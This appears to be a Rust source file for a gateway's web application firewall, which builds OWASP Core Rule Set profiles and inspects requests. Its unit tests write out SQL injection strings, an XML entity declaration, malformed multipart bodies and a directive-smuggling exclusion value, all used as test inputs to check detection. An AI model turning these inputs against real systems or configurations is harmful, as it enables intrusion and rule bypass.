//! Web application firewall, built only with the `waf` feature: the OWASP
//! Core Rule Set, run by zentinel-modsec on the requests of the route rules
//! the controller gives a WAF profile (WAFPolicy).
//!
//! - `GW_WAF_CRS_DIR`: where the Core Rule Set is, with `crs-setup.conf`
//!   and `rules/`; [`CRS_DIR`] unless set.
//!
//! Each profile (paranoia level, technologies, exclusions, mode) is
//! compiled once, when a configuration first names it, on the xDS thread
//! before the configuration is used; later configurations reuse it. A rule
//! whose profile did not compile is answered 503: a request is never
//! forwarded with fewer rules than its policy asks for.
//!
//! A panic in the rules engine is caught where the engine is called: one
//! while compiling a profile leaves that profile out (its rules are answered
//! 503, as any profile that did not compile), and one while inspecting a
//! request is [`Verdict::Failed`] for that request. Neither reaches the xDS
//! thread or a worker thread, so routes without a profile never notice.
//!
//! What is inspected: the request line, the headers and a body of at most
//! [`BODY_LIMIT`], whether it says its length or not (chunked). The body is
//! read before the request is forwarded, so the backend gets nothing of a
//! request the rules deny. Responses are not inspected.
//!
//! A body that says it is longer is answered 413, or, when the profile
//! passes large bodies, goes to the backend uninspected (its headers and
//! arguments are still inspected), as AWS WAF and the other cloud WAFs can
//! do past their limits. A body of unknown length that turns out longer is
//! answered 413 either way: Pingora keeps only [`BODY_LIMIT`] of a body it
//! has read, so it could not forward the rest. DetectionOnly reads no body
//! of unknown length, as it must forward whatever it gets, and passes large
//! bodies. A gRPC body is read only when it says its length and fits: a
//! stream need not end before the backend answers.

use std::collections::{BTreeMap, HashMap};
use std::fmt::Write as _;
use std::net::SocketAddr;
use std::path::{Path, PathBuf};
use std::sync::{Arc, OnceLock};
use std::time::{Duration, Instant};

use gw_model::v1alpha1::{HttpRouteTable, WafExclusion, WafProfile, WafScope, WafTechnology};
use log::{debug, error, info, log_enabled, warn};
use pingora::prelude::*;
use zentinel_modsec::{ModSecurity, Transaction};

/// The longest body the rules see: what Pingora keeps of a request body to
/// send it again, and so what it can still forward after reading it.
pub const BODY_LIMIT: usize = 64 * 1024;

/// Where the proxy image has the Core Rule Set.
pub const CRS_DIR: &str = "/usr/share/krust-gateway/crs";

/// The Core Rule Set's tags for each technology. A rule with some of these
/// tags runs when one of its technologies is listed.
const TECHNOLOGY_TAGS: &[(WafTechnology, &[&str])] = &[
    (WafTechnology::Sql, &["attack-sqli"]),
    (WafTechnology::Php, &["language-php"]),
    (WafTechnology::Java, &["language-java"]),
    (WafTechnology::Nodejs, &["platform-nodejs", "language-javascript"]),
    (WafTechnology::Unix, &["platform-unix", "language-shell"]),
    (WafTechnology::Windows, &["platform-windows", "language-powershell"]),
];

/// Scope RCE leaves out the rules with these tags: those against protocol
/// abuse, file inclusion, SQL injection, XSS, session fixation and
/// scanners. Left are the rules against command, PHP, Java and generic code
/// injection (932, 933, 934, 944) and the anomaly scoring.
const RCE_OUT_TAGS: &[&str] = &[
    "attack-protocol",
    "attack-multipart-header",
    "attack-deprecated-header",
    "attack-lfi",
    "attack-rfi",
    "attack-xss",
    "attack-sqli",
    "attack-fixation",
    "attack-reputation-scanner",
    "attack-generic",
];

/// Rules with those tags that scope RCE keeps, as they stop RCE exploits:
/// 920420, a content type not allowed (Java serialized objects; not
/// PHPUnit's `eval-stdin.php` sent as text/plain, which is allowed), and
/// 930100/930110, path traversal (NemesIIS, CVE-2026-142748). With them
/// 3.3% of the clean requests in the measurements of docs/design/waf.md
/// are denied, against 2.5% without: 920420's doing, 930100 and 930110
/// denied none.
const RCE_KEEP: &[u32] = &[920420, 930100, 930110];

/// Scope RCE allows these content types: CRS's, and text/plain, which
/// browsers' beacons (`navigator.sendBeacon`) send.
const RCE_CONTENT_TYPES: &str = "|application/x-www-form-urlencoded| |multipart/form-data| |text/xml| |application/xml| |application/soap+xml| |application/json| |text/plain|";

/// One compiled profile.
pub struct Waf {
    engine: ModSecurity,
    /// Matches are logged, and the request goes on.
    pub detection_only: bool,
    /// A body that says it is longer than [`BODY_LIMIT`] is forwarded
    /// uninspected instead of answered 413.
    pass_large_bodies: bool,
}

/// What the rules decided.
#[derive(Debug, PartialEq, Eq)]
pub enum Verdict {
    Pass,
    /// The rules engine panicked: the request was not fully inspected.
    Failed,
    /// Answer with this status, or close the connection when `drop` is set.
    Deny { status: u16, drop: bool, rules: Vec<String> },
    /// The body is longer than the rules can see: answer 413.
    TooLarge,
}

/// What the rules made of a request.
pub struct Inspection {
    pub verdict: Verdict,
    /// The rules that matched, by ID, each once, in the order they matched:
    /// with the Core Rule Set, those that added to the anomaly score and the
    /// one that compared it with the threshold (949110).
    pub matched: Vec<String>,
    /// Why the request's body went to the backend uninspected, if it did:
    /// "too_large" (over [`BODY_LIMIT`]) or "unknown_length" (DetectionOnly,
    /// or a gRPC stream).
    pub body_skipped: Option<&'static str>,
    /// Time spent running the rules, not waiting for the body.
    pub engine_time: Duration,
}

/// The profiles of a configuration, by name.
#[derive(Default)]
pub struct Profiles(HashMap<String, Arc<Waf>>);

impl Profiles {
    /// Compiles the profiles the tables name that `previous` does not have.
    /// One that does not compile is left out, and logged.
    pub fn build(tables: &[HttpRouteTable], previous: &Profiles) -> Profiles {
        Self::build_with(tables, previous, |p| crs().and_then(|crs| Waf::compile(p, crs)))
    }

    fn build_with(
        tables: &[HttpRouteTable],
        previous: &Profiles,
        compile: impl Fn(&WafProfile) -> Result<Arc<Waf>, String>,
    ) -> Profiles {
        let mut out = HashMap::new();
        for p in tables.iter().flat_map(|t| &t.rules).filter_map(|r| r.waf.as_ref()) {
            if out.contains_key(&p.name) {
                continue;
            }
            let waf = match previous.0.get(&p.name) {
                Some(w) => Some(w.clone()),
                None => guarded(|| compile(p))
                    .unwrap_or_else(|| Err("the rules engine panicked".into()))
                    .inspect_err(|e| error!("waf profile {}: {e}", p.name))
                    .ok(),
            };
            if let Some(w) = waf {
                out.insert(p.name.clone(), w);
            }
        }
        Profiles(out)
    }

    pub fn get(&self, name: &str) -> Option<&Arc<Waf>> {
        self.0.get(name)
    }

    pub fn len(&self) -> usize {
        self.0.len()
    }
}

/// The Core Rule Set on disk.
struct Crs {
    dir: PathBuf,
    /// The technologies of each rule that has some.
    technologies: BTreeMap<u32, Vec<WafTechnology>>,
    /// The rules scope RCE leaves out.
    rce_out: Vec<u32>,
    /// Whether `unicode.mapping` is there, ModSecurity's code page map:
    /// `urlDecodeUni` needs it to map `%uff0e` to `.`, as ModSecurity does.
    unicode_map: bool,
}

/// The Core Rule Set, read once.
fn crs() -> Result<&'static Crs, String> {
    static CRS: OnceLock<Result<Crs, String>> = OnceLock::new();
    CRS.get_or_init(|| {
        let dir = PathBuf::from(std::env::var("GW_WAF_CRS_DIR").unwrap_or_else(|_| CRS_DIR.into()));
        let crs = Crs::read(&dir)?;
        info!("waf: Core Rule Set in {}, {} rules for some technology", dir.display(), crs.technologies.len());
        Ok(crs)
    })
    .as_ref()
    .map_err(Clone::clone)
}

impl Crs {
    fn read(dir: &Path) -> Result<Crs, String> {
        let rules = dir.join("rules");
        let mut technologies = BTreeMap::new();
        let mut rce_out = Vec::new();
        let entries = std::fs::read_dir(&rules).map_err(|e| format!("{}: {e}", rules.display()))?;
        for entry in entries {
            let path = entry.map_err(|e| format!("{}: {e}", rules.display()))?.path();
            let name = path.file_name().and_then(|n| n.to_str()).unwrap_or_default();
            if name.starts_with("REQUEST-") && name.ends_with(".conf") {
                let text = std::fs::read_to_string(&path).map_err(|e| format!("{}: {e}", path.display()))?;
                technologies.extend(rule_technologies(&text));
                rce_out.extend(rce_removed(&text));
            }
        }
        if technologies.is_empty() {
            return Err(format!("{}: no Core Rule Set rules", rules.display()));
        }
        let unicode_map = dir.join("unicode.mapping").is_file();
        if !unicode_map {
            warn!("waf: no unicode.mapping in {}: %u escapes of full-width characters are not mapped", dir.display());
        }
        rce_out.sort_unstable();
        Ok(Crs { dir: dir.to_path_buf(), technologies, rce_out, unicode_map })
    }
}

/// The technologies of each rule of a rules file that has some tag of
/// [`TECHNOLOGY_TAGS`].
fn rule_technologies(text: &str) -> Vec<(u32, Vec<WafTechnology>)> {
    rule_tags(text)
        .into_iter()
        .filter_map(|(id, tags)| {
            let mut techs = Vec::new();
            for tag in tags {
                for (tech, names) in TECHNOLOGY_TAGS {
                    if names.contains(&tag.as_str()) && !techs.contains(tech) {
                        techs.push(*tech);
                    }
                }
            }
            (!techs.is_empty()).then_some((id, techs))
        })
        .collect()
}

/// The rules of a rules file that scope RCE leaves out.
fn rce_removed(text: &str) -> Vec<u32> {
    rule_tags(text)
        .into_iter()
        .filter(|(id, tags)| !RCE_KEEP.contains(id) && tags.iter().any(|t| RCE_OUT_TAGS.contains(&t.as_str())))
        .map(|(id, _)| id)
        .collect()
}

/// The tags of each rule of a rules file.
fn rule_tags(text: &str) -> Vec<(u32, Vec<String>)> {
    let mut out = Vec::new();
    // A directive goes on while its lines end with a backslash.
    let mut directive = String::new();
    for line in text.lines() {
        let line = line.trim();
        if let Some(part) = line.strip_suffix('\\') {
            directive.push_str(part);
            directive.push(' ');
            continue;
        }
        directive.push_str(line);
        let d = std::mem::take(&mut directive);
        if !d.starts_with("SecRule") && !d.starts_with("SecAction") {
            continue;
        }
        let Some(id) = action(&d, "id:").and_then(|v| v.parse().ok()) else {
            continue; // the rest of a chain: its first rule has the tags
        };
        let mut tags = Vec::new();
        let mut rest = d.as_str();
        while let Some(i) = rest.find("tag:'") {
            rest = &rest[i + 5..];
            tags.push(rest[..rest.find('\'').unwrap_or(rest.len())].to_string());
        }
        out.push((id, tags));
    }
    out
}

/// The value of an action such as `id:942100` in a directive.
fn action<'a>(d: &'a str, name: &str) -> Option<&'a str> {
    let i = d.match_indices(name).map(|(i, _)| i).find(|&i| i > 0 && matches!(d.as_bytes()[i - 1], b'"' | b',' | b' '))?;
    let v = &d[i + name.len()..];
    Some(&v[..v.find(|c: char| !c.is_ascii_digit()).unwrap_or(v.len())])
}

impl Waf {
    fn compile(p: &WafProfile, crs: &Crs) -> Result<Arc<Waf>, String> {
        let rules = directives(p, crs)?;
        let engine = ModSecurity::from_string(&rules).map_err(|e| e.to_string())?;
        info!("waf profile {}: {} rules, paranoia level {}", p.name, engine.rule_count(), p.paranoia_level);
        Ok(Arc::new(Waf {
            engine,
            detection_only: p.detection_only,
            pass_large_bodies: p.pass_large_bodies || p.detection_only,
        }))
    }

    #[cfg(test)]
    fn from_rules(rules: &str) -> Self {
        Waf { engine: ModSecurity::from_string(rules).expect("rules"), detection_only: false, pass_large_bodies: false }
    }

    /// Runs the rules on the request, reading its body when [`BODY_LIMIT`]
    /// allows. A body that was read is forwarded from Pingora's buffer.
    /// `original` is the request target before the proxy normalized its
    /// path, if it did: the rules see that one.
    pub async fn inspect(&self, session: &mut Session, port: u16, original: Option<&http::Uri>) -> Result<Inspection> {
        let client = session.client_addr().and_then(|a| a.as_inet()).copied();
        let start = Instant::now();
        let failed = |session: &Session, engine_time| {
            let req = session.req_header();
            warn!("waf: the rules engine panicked on {} {}", req.method, req.uri.path());
            Ok(Inspection { verdict: Verdict::Failed, matched: Vec::new(), body_skipped: None, engine_time })
        };
        let Some((mut tx, early)) = guarded(|| {
            let tx = self.head(session.req_header(), original, client, port);
            let early = verdict(&tx);
            (tx, early)
        }) else {
            return failed(session, start.elapsed());
        };
        let mut engine_time = start.elapsed();
        if let Some(verdict) = early {
            log_matches(&tx);
            return Ok(Inspection { verdict, matched: matched(&tx), body_skipped: None, engine_time });
        }
        let req = session.req_header();
        let length = req
            .headers
            .get(http::header::CONTENT_LENGTH)
            .and_then(|v| v.to_str().ok())
            .and_then(|v| v.parse::<usize>().ok());
        let grpc = req
            .headers
            .get(http::header::CONTENT_TYPE)
            .and_then(|v| v.to_str().ok())
            .is_some_and(|v| v.get(..16).is_some_and(|p| p.eq_ignore_ascii_case("application/grpc")));
        let mut body_skipped = None;
        if !session.as_mut().is_body_empty() {
            let read = match length {
                Some(l) if l <= BODY_LIMIT => true,
                Some(_) if self.pass_large_bodies || grpc => {
                    body_skipped = Some("too_large");
                    false
                }
                Some(_) => return Ok(too_large(engine_time)),
                None if self.detection_only || grpc => {
                    body_skipped = Some("unknown_length");
                    false
                }
                None => true,
            };
            if read {
                session.as_mut().enable_retry_buffering();
                // After a panic the rest of the body is still read, so
                // that all of it is in the buffer to forward.
                let mut panicked = false;
                let mut total = 0;
                while let Some(chunk) = session.read_request_body().await? {
                    // Only a body of unknown length can get here: Pingora
                    // stops a longer one at its Content-Length.
                    total += chunk.len();
                    if total > BODY_LIMIT {
                        return Ok(too_large(engine_time));
                    }
                    if panicked {
                        continue;
                    }
                    let start = Instant::now();
                    match guarded(|| tx.append_request_body(&chunk)) {
                        Some(r) => r.or_err(ErrorType::InternalError, "waf body")?,
                        None => panicked = true,
                    }
                    engine_time += start.elapsed();
                }
                if panicked {
                    return failed(session, engine_time);
                }
            }
        }
        let start = Instant::now();
        let Some(verdict) = guarded(|| body(&mut tx)) else {
            return failed(session, engine_time + start.elapsed());
        };
        engine_time += start.elapsed();
        Ok(Inspection { verdict, matched: matched(&tx), body_skipped, engine_time })
    }

    /// Phase 1: the request line and headers.
    fn head(&self, req: &RequestHeader, original: Option<&http::Uri>, client: Option<SocketAddr>, port: u16) -> Transaction {
        let mut tx = self.engine.new_transaction();
        if let Some(c) = client {
            tx.set_client_addr(&c.ip().to_string(), c.port());
        }
        tx.set_server_addr("0.0.0.0", port);
        let target = original.unwrap_or(&req.uri).path_and_query().map_or("/", |p| p.as_str());
        let version = match req.version {
            http::Version::HTTP_2 => "HTTP/2.0",
            http::Version::HTTP_10 => "HTTP/1.0",
            _ => "HTTP/1.1",
        };
        // Errors here are the engine's own, about input it could not take:
        // the rules then see less, as with a body that is too long.
        let _ = tx.process_uri_bytes(target.as_bytes(), req.method.as_str().as_bytes(), version.as_bytes());
        // An HTTP/2 request names its host in :authority, not in a header.
        if !req.headers.contains_key(http::header::HOST)
            && let Some(a) = req.uri.authority()
        {
            let _ = tx.add_request_header("Host", a.as_str());
        }
        for (name, value) in &req.headers {
            let _ = tx.add_request_header_bytes(name.as_str().as_bytes(), value.as_bytes());
        }
        let _ = tx.process_request_headers();
        tx
    }
}

fn too_large(engine_time: Duration) -> Inspection {
    Inspection { verdict: Verdict::TooLarge, matched: Vec::new(), body_skipped: None, engine_time }
}

/// Phase 2: the body, if it was appended, and the arguments.
fn body(tx: &mut Transaction) -> Verdict {
    let _ = tx.process_request_body();
    log_matches(tx);
    verdict(tx).unwrap_or(Verdict::Pass)
}

/// Runs a call into the rules engine; None if it panicked. The engine is
/// young (see docs/design/waf.md): a bug in it costs the request or the
/// profile it was working on, not the thread that called it.
fn guarded<T>(f: impl FnOnce() -> T) -> Option<T> {
    std::panic::catch_unwind(std::panic::AssertUnwindSafe(f)).ok()
}

/// The IDs of the rules that matched, each once, in order.
fn matched(tx: &Transaction) -> Vec<String> {
    let mut ids: Vec<String> = Vec::new();
    for id in tx.messages().iter().filter_map(|m| m.rule_id.as_ref()) {
        if !ids.contains(id) {
            ids.push(id.clone());
        }
    }
    ids
}

/// Every rule that matched, as ModSecurity logs it, at debug level
/// (`RUST_LOG=gw_proxy::waf=debug`): what to read when tuning exclusions,
/// and what the Core Rule Set's regression tests check.
fn log_matches(tx: &Transaction) {
    if log_enabled!(log::Level::Debug) {
        for m in tx.messages() {
            debug!("waf match {}", m.log_line());
        }
    }
}

fn verdict(tx: &Transaction) -> Option<Verdict> {
    let i = tx.intervention()?;
    let status = if (400..600).contains(&i.status) { i.status } else { 403 };
    Some(Verdict::Deny { status, drop: i.drop_connection, rules: i.rule_ids.clone() })
}

/// A body the engine could not read as its Content-Type says, or that a
/// backend may read otherwise: the other rules saw only part of it, or none,
/// so passing it on would be a way around them. The rules and their IDs are
/// those of ModSecurity's modsecurity.conf-recommended, which the Core Rule
/// Set expects to be loaded with it; an exclusion can name them. Its 200007
/// is left out: it is for engines that stop at the 1,000th argument, and this
/// one reads every field of a form.
const BODY_RULES: &str = r#"
SecRule REQBODY_ERROR "!@eq 0" "id:200002,phase:2,t:none,log,deny,status:400,msg:'Failed to parse request body.',logdata:'%{reqbody_error_msg}',severity:2"
SecRule MULTIPART_STRICT_ERROR "!@eq 0" "id:200003,phase:2,t:none,log,deny,status:400,msg:'Multipart request body failed strict validation.',severity:2"
SecRule MULTIPART_UNMATCHED_BOUNDARY "@eq 1" "id:200004,phase:2,t:none,log,deny,msg:'Multipart parser detected a possible unmatched boundary.',severity:2"
SecRule MULTIPART_PART_HEADERS "@rx (?i)\bname\s*=\s*\x22(?:[^\x22\x5c]|\x5c.)*?\x5c?\bfilename\*?\s*=" "id:200016,phase:2,t:none,log,deny,status:400,msg:'Multipart: filename parameter inside a quoted part name',severity:2"
"#;

/// The ModSecurity directives of a profile. The engine always blocks:
/// [`Waf::detection_only`] decides what becomes of a verdict, so that a
/// profile in detection logs the rules that would have denied.
fn directives(p: &WafProfile, crs: &Crs) -> Result<String, String> {
    let dir = crs.dir.to_str().ok_or("the Core Rule Set directory is not UTF-8")?;
    if dir.contains(['"', '*', '?', '[']) || dir.chars().any(char::is_whitespace) {
        return Err(format!("{dir}: unsupported characters in the Core Rule Set directory"));
    }
    let paranoia = p.paranoia_level.clamp(1, 4);
    let mut d = String::new();
    // Writing to a String cannot fail.
    let _ = writeln!(d, "SecRuleEngine On\nSecRequestBodyAccess On");
    if crs.unicode_map {
        // Code page 20127 (US-ASCII), as ModSecurity's modsecurity.conf.
        let _ = writeln!(d, "SecUnicodeMapFile {dir}/unicode.mapping 20127");
    }
    d.push_str(BODY_RULES.trim_start());
    let _ = writeln!(d, "Include {dir}/crs-setup.conf");
    let _ = writeln!(
        d,
        "SecAction \"id:900000,phase:1,pass,t:none,nolog,tag:'OWASP_CRS',setvar:tx.blocking_paranoia_level={paranoia}\""
    );
    // The rules read XML attributes too: the Core Rule Set's 4.25 LTS leaves
    // that off unless this is set, and a payload in one would pass.
    let _ = writeln!(
        d,
        "SecAction \"id:900510,phase:1,pass,t:none,nolog,tag:'OWASP_CRS',setvar:tx.crs_xml_attr_inspect=1\""
    );
    let rce = p.scope() == WafScope::Rce;
    if rce {
        let _ = writeln!(
            d,
            "SecAction \"id:900220,phase:1,pass,t:none,nolog,tag:'OWASP_CRS',setvar:'tx.allowed_request_content_type={RCE_CONTENT_TYPES}'\""
        );
    }
    let _ = writeln!(d, "Include {dir}/rules/REQUEST-*.conf");
    if rce {
        for ids in crs.rce_out.chunks(64) {
            let ids: Vec<String> = ids.iter().map(u32::to_string).collect();
            let _ = writeln!(d, "SecRuleRemoveById {}", ids.join(" "));
        }
        // Akamai Bot Manager's cookie looks like a Unix command to 932270:
        // 85% of the clean requests it denied in the measurements.
        let _ = writeln!(d, "SecRuleUpdateTargetById 932270 \"!REQUEST_COOKIES:_abck\"");
    }
    // A rule runs when one of its technologies is listed: some are for
    // both Unix and Windows.
    let without: Vec<WafTechnology> = p.without().collect();
    let removed: Vec<String> = crs
        .technologies
        .iter()
        .filter(|(_, techs)| techs.iter().all(|t| without.contains(t)))
        .map(|(id, _)| id.to_string())
        .collect();
    for ids in removed.chunks(64) {
        let _ = writeln!(d, "SecRuleRemoveById {}", ids.join(" "));
    }
    for e in &p.exclusions {
        exclusion(&mut d, e)?;
    }
    Ok(d)
}

/// An exclusion's directives. The controller's CRD validates the same.
fn exclusion(d: &mut String, e: &WafExclusion) -> Result<(), String> {
    if e.rule_ids.is_empty() && e.tags.is_empty() {
        return Err("an exclusion names no rule and no tag".into());
    }
    for tag in &e.tags {
        if tag.is_empty() || tag.len() > 64 || !tag.bytes().all(|b| b.is_ascii_alphanumeric() || b"_./-".contains(&b)) {
            return Err(format!("exclusion tag {tag:?}"));
        }
    }
    let ids: Vec<String> = e.rule_ids.iter().filter(|&&id| id > 0).map(u32::to_string).collect();
    if e.target.is_empty() {
        if !ids.is_empty() {
            let _ = writeln!(d, "SecRuleRemoveById {}", ids.join(" "));
        }
        for tag in &e.tags {
            let _ = writeln!(d, "SecRuleRemoveByTag \"{tag}\"");
        }
        return Ok(());
    }
    let valid = e.target.split_once(':').is_some_and(|(collection, key)| {
        ["ARGS", "ARGS_NAMES", "REQUEST_HEADERS", "REQUEST_COOKIES", "REQUEST_COOKIES_NAMES"].contains(&collection)
            && (1..=128).contains(&key.len())
            && key.bytes().all(|b| b.is_ascii_alphanumeric() || b"_.-".contains(&b))
    });
    if !valid {
        return Err(format!("exclusion target {:?}", e.target));
    }
    for id in &ids {
        let _ = writeln!(d, "SecRuleUpdateTargetById {id} \"!{}\"", e.target);
    }
    for tag in &e.tags {
        let _ = writeln!(d, "SecRuleUpdateTargetByTag \"{tag}\" \"!{}\"", e.target);
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    const RULES: &str = r#"
SecRuleEngine On
SecRequestBodyAccess On
SecRule ARGS "@rx (?i)union\s+select" "id:1,phase:2,deny,status:403,t:urlDecodeUni"
SecRule REQUEST_HEADERS:User-Agent "@streq evil" "id:2,phase:1,deny,status:403"
"#;

    fn request(method: &str, target: &str, headers: &[(&str, &str)]) -> RequestHeader {
        let mut r = RequestHeader::build(method, target.as_bytes(), None).unwrap();
        for (n, v) in headers {
            r.insert_header(n.to_string(), *v).unwrap();
        }
        r
    }

    fn run(waf: &Waf, req: &RequestHeader, data: &[u8]) -> Verdict {
        let mut tx = waf.head(req, None, None, 80);
        if let Some(v) = verdict(&tx) {
            return v;
        }
        tx.append_request_body(data).unwrap();
        body(&mut tx)
    }

    fn deny(rule: &str) -> Verdict {
        Verdict::Deny { status: 403, drop: false, rules: vec![rule.into()] }
    }

    #[test]
    fn denies_what_the_rules_deny() {
        let waf = Waf::from_rules(RULES);
        let get = |t: &str| request("GET", t, &[("Host", "a.example")]);
        assert_eq!(run(&waf, &get("/?q=books"), b""), Verdict::Pass);
        assert_eq!(run(&waf, &get("/?q=1%20UNION%20SELECT%20x"), b""), deny("1"));
        assert_eq!(run(&waf, &request("GET", "/", &[("User-Agent", "evil")]), b""), deny("2"));
        let form = request("POST", "/", &[("Content-Type", "application/x-www-form-urlencoded")]);
        assert_eq!(run(&waf, &form, b"q=books"), Verdict::Pass);
        assert_eq!(run(&waf, &form, b"q=1+union+select+x"), deny("1"));
    }

    const TAGGED: &str = r#"
SecRule ARGS "@rx a" \
    "id:932100,\
    phase:2,\
    tag:'platform-unix',\
    tag:'attack-rce',\
    chain"
    SecRule ARGS "@rx b" "t:none,tag:'platform-windows'"
SecRule ARGS "@rx c" "id:932120,phase:2,tag:'platform-unix',tag:'platform-windows'"
SecRule ARGS "@rx d" "id:942100,phase:2,tag:'attack-sqli'"
SecRule ARGS "@rx e" "id:941100,phase:2,tag:'attack-xss'"
"#;

    #[test]
    fn reads_the_technologies_of_rules() {
        use WafTechnology::*;
        let got: BTreeMap<u32, Vec<WafTechnology>> = rule_technologies(TAGGED).into_iter().collect();
        let want = BTreeMap::from([(932100, vec![Unix]), (932120, vec![Unix, Windows]), (942100, vec![Sql])]);
        assert_eq!(got, want);
    }

    fn profile(without: &[WafTechnology], exclusions: Vec<WafExclusion>) -> WafProfile {
        WafProfile {
            name: "p".into(),
            paranoia_level: 2,
            without: without.iter().map(|&t| t as i32).collect(),
            exclusions,
            ..Default::default()
        }
    }

    fn crs_of(text: &str) -> Crs {
        Crs {
            dir: "/crs".into(),
            technologies: rule_technologies(text).into_iter().collect(),
            rce_out: rce_removed(text),
            unicode_map: false,
        }
    }

    #[test]
    fn removes_rules_for_no_listed_technology() {
        use WafTechnology::*;
        let d = directives(&profile(&[Unix, Sql], vec![]), &crs_of(TAGGED)).unwrap();
        // 932120 is for Windows too, which is listed.
        assert!(d.contains("SecRuleRemoveById 932100 942100\n"), "{d}");
        assert!(d.contains("blocking_paranoia_level=2"), "{d}");
        let all = directives(&profile(&[], vec![]), &crs_of(TAGGED)).unwrap();
        assert!(!all.contains("SecRuleRemoveById"), "{all}");
    }

    #[test]
    fn writes_exclusions() {
        let ex = |ids: &[u32], tags: &[&str], target: &str| WafExclusion {
            rule_ids: ids.to_vec(),
            tags: tags.iter().map(|t| t.to_string()).collect(),
            target: target.into(),
        };
        let d = directives(
            &profile(&[], vec![ex(&[942100, 942200], &[], ""), ex(&[], &["attack-xss"], ""), ex(&[942100], &["attack-sqli"], "ARGS:q")]),
            &crs_of(TAGGED),
        )
        .unwrap();
        for line in [
            "SecRuleRemoveById 942100 942200",
            "SecRuleRemoveByTag \"attack-xss\"",
            "SecRuleUpdateTargetById 942100 \"!ARGS:q\"",
            "SecRuleUpdateTargetByTag \"attack-sqli\" \"!ARGS:q\"",
        ] {
            assert!(d.lines().any(|l| l == line), "{line} in {d}");
        }
        for bad in [ex(&[1], &[], "ARGS:q\"\nSecRuleEngine Off"), ex(&[1], &[], "TX:x"), ex(&[], &["a\" b"], ""), ex(&[], &[], "")] {
            assert!(directives(&profile(&[], vec![bad.clone()]), &crs_of(TAGGED)).is_err(), "{bad:?}");
        }
    }

    #[test]
    fn exclusions_apply() {
        let rules = format!("{RULES}SecRuleUpdateTargetById 1 \"!ARGS:q\"\nSecRuleRemoveById 2\n");
        let waf = Waf::from_rules(&rules);
        assert_eq!(run(&waf, &request("GET", "/?q=1%20UNION%20SELECT%20x", &[]), b""), Verdict::Pass);
        assert_eq!(run(&waf, &request("GET", "/?r=1%20UNION%20SELECT%20x", &[]), b""), deny("1"));
        assert_eq!(run(&waf, &request("GET", "/", &[("User-Agent", "evil")]), b""), Verdict::Pass);
    }

    #[test]
    fn verdict_status_and_drop() {
        let rules = r#"
SecRuleEngine On
SecRule ARGS:a "@streq 1" "id:1,phase:1,deny,status:406"
SecRule ARGS:a "@streq 2" "id:2,phase:1,deny,status:200"
SecRule ARGS:a "@streq 3" "id:3,phase:1,drop"
SecRule ARGS:a "@streq 4" "id:4,phase:1,pass,log"
"#;
        let waf = Waf::from_rules(rules);
        let get = |q: &str| run(&waf, &request("GET", &format!("/?a={q}"), &[]), b"");
        assert_eq!(get("1"), Verdict::Deny { status: 406, drop: false, rules: vec!["1".into()] });
        // A status that is not an error is no answer to a denied request.
        assert_eq!(get("2"), Verdict::Deny { status: 403, drop: false, rules: vec!["2".into()] });
        assert!(matches!(get("3"), Verdict::Deny { drop: true, .. }));
        assert_eq!(get("4"), Verdict::Pass);
    }

    /// The rules see the target as the client sent it, not as the proxy
    /// normalized it for routing: `https://` merged into `https:/` would hide
    /// a remote file inclusion.
    #[test]
    fn original_target() {
        let waf = Waf::from_rules("SecRuleEngine On\nSecRule REQUEST_FILENAME \"@contains https://\" \"id:1,phase:1,deny\"\n");
        let normalized = request("GET", "/get/https:/example.com/", &[]);
        let sent = http::Uri::from_static("/get/https://example.com/");
        assert_eq!(run(&waf, &normalized, b""), Verdict::Pass);
        let tx = waf.head(&normalized, Some(&sent), None, 80);
        assert!(matches!(verdict(&tx), Some(Verdict::Deny { .. })));
    }

    /// HTTP/2 names the host in :authority: the rules see it as Host.
    #[test]
    fn authority_is_the_host() {
        let waf = Waf::from_rules("SecRuleEngine On\nSecRule REQUEST_HEADERS:Host \"@streq evil.example\" \"id:1,phase:1,deny\"\n");
        let mut h2 = RequestHeader::build("GET", b"/", None).unwrap();
        h2.set_uri(http::Uri::from_static("https://evil.example/"));
        h2.set_version(http::Version::HTTP_2);
        assert!(matches!(run(&waf, &h2, b""), Verdict::Deny { .. }));
        let h1 = request("GET", "/", &[("Host", "evil.example")]);
        assert!(matches!(run(&waf, &h1, b""), Verdict::Deny { .. }));
        assert_eq!(run(&waf, &request("GET", "/", &[("Host", "good.example")]), b""), Verdict::Pass);
    }

    /// A JSON body is parsed: its fields are ARGS.
    #[test]
    fn json_body() {
        let rules = format!("{RULES}SecRule REQUEST_HEADERS:Content-Type \"@contains json\" \"id:3,phase:1,pass,nolog,ctl:requestBodyProcessor=JSON\"\n");
        let waf = Waf::from_rules(&rules);
        let json = request("POST", "/", &[("Content-Type", "application/json")]);
        assert_eq!(run(&waf, &json, br#"{"q":"books"}"#), Verdict::Pass);
        assert_eq!(run(&waf, &json, br#"{"user":{"q":"1 union select x"}}"#), deny("1"));
    }

    /// A body that the engine cannot read whole is not passed on.
    #[test]
    fn unreadable_bodies() {
        let waf = Waf::from_rules(&format!("SecRuleEngine On\nSecRequestBodyAccess On\n{BODY_RULES}"));
        let post = |content_type: &str, data: &str| {
            let headers = [("Content-Type", content_type)];
            match run(&waf, &request("POST", "/", &headers), data.as_bytes()) {
                Verdict::Deny { status, rules, .. } => format!("{status} {}", rules.join(" ")),
                Verdict::Pass => "pass".into(),
                _ => "other".into(),
            }
        };
        let json = "application/json";
        assert_eq!(post(json, r#"{"q":"books"}"#), "pass");
        assert_eq!(post(json, r#"{"q":"books"} trailing"#), "400 200002");
        assert_eq!(post("application/vnd.api+json", "{q:1}"), "400 200002");
        assert_eq!(post("text/xml", "<a>books</a>"), "pass");
        assert_eq!(post("text/xml", r#"<!DOCTYPE a [<!ENTITY e "x">]><a>&e;</a>"#), "400 200002");
        let form = "multipart/form-data; boundary=b";
        let part = |head: &str, end: &str| format!("--b\r\nContent-Disposition: form-data; name=\"q\"{head}\r\n\r\nbooks{end}");
        assert_eq!(post(form, &part("", "\r\n--b--\r\n")), "pass");
        assert_eq!(post(form, &part("; filename=\"a.txt\"", "\r\n--b--")), "pass");
        assert_eq!(post(form, &part("", "")), "400 200002");
        assert_eq!(post(form, &part("; filename*=utf-8''a.php", "\r\n--b--\r\n")), "400 200003");
        assert_eq!(post(form, &part("", "\r\n--other\r\n")), "400 200002");
        assert_eq!(post(form, &part("", "\r\n--b--\r\n").replace("\"q\"", "\"q; filename=a.php\"")), "400 200016");
        // Any form field is read, however many
        assert_eq!(post("application/x-www-form-urlencoded", &"a=1&".repeat(5000)), "pass");
        // No body, whatever its type (an empty POST, or one passed unread)
